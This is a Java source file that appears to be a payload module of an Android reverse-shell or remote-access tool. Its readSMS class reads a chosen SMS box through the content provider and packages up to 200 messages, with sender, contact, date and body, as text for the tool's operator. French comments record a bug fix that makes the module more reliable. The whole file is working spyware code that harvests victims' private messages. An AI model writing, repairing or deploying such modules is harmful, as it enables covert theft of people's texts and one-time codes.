package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

import java.util.Date;

public class readSMS {
    Context context;

    public readSMS(Context context) {
        this.context = context;
    }

    /**
     * [FIX] curseur ferme, permissions/erreurs gerees, date SMS en millisecondes
     * (l'ancien code multipliait par 1000 une valeur deja en ms) et message clair
     * si la boite est vide.
     */
    public String readSMSBox(String box) {
        Uri SMSURI = Uri.parse("content://sms/" + box);
        Cursor cur = null;
        try {
            cur = context.getContentResolver().query(SMSURI, null, null, null, null);
            if (cur == null) {
                return "Boite SMS inaccessible (permission READ_SMS ?).\n";
            }
            if (!cur.moveToFirst()) {
                return "Aucun SMS dans la boite " + box + ".\n";
            }
            StringBuilder sms = new StringBuilder();
            int idx = 0;
            do {
                String number = cur.getString(cur.getColumnIndexOrThrow("address"));
                long date = cur.getLong(cur.getColumnIndexOrThrow("date"));
                String person = cur.getString(cur.getColumnIndexOrThrow("person"));
                String body = cur.getString(cur.getColumnIndexOrThrow("body"));
                sms.append("#").append(idx).append("\n")
                        .append("Number : ").append(number == null ? "inconnu" : number).append("\n")
                        .append("Person : ").append(person == null ? "inconnu" : person).append("\n")
                        .append("Date : ").append(new Date(date)).append("\n")
                        .append("Body : ").append(body == null ? "" : body).append("\n\n");
                idx++;
            } while (cur.moveToNext() && idx < 200);
            return sms.toString();
        } catch (SecurityException se) {
            return "Permission READ_SMS refusee.\n";
        } catch (Exception e) {
            return "Erreur lecture SMS : " + e.getMessage() + "\n";
        } finally {
            if (cur != null) {
                try {
                    cur.close();
                } catch (Exception ignored) {
                }
            }
        }
    }
}
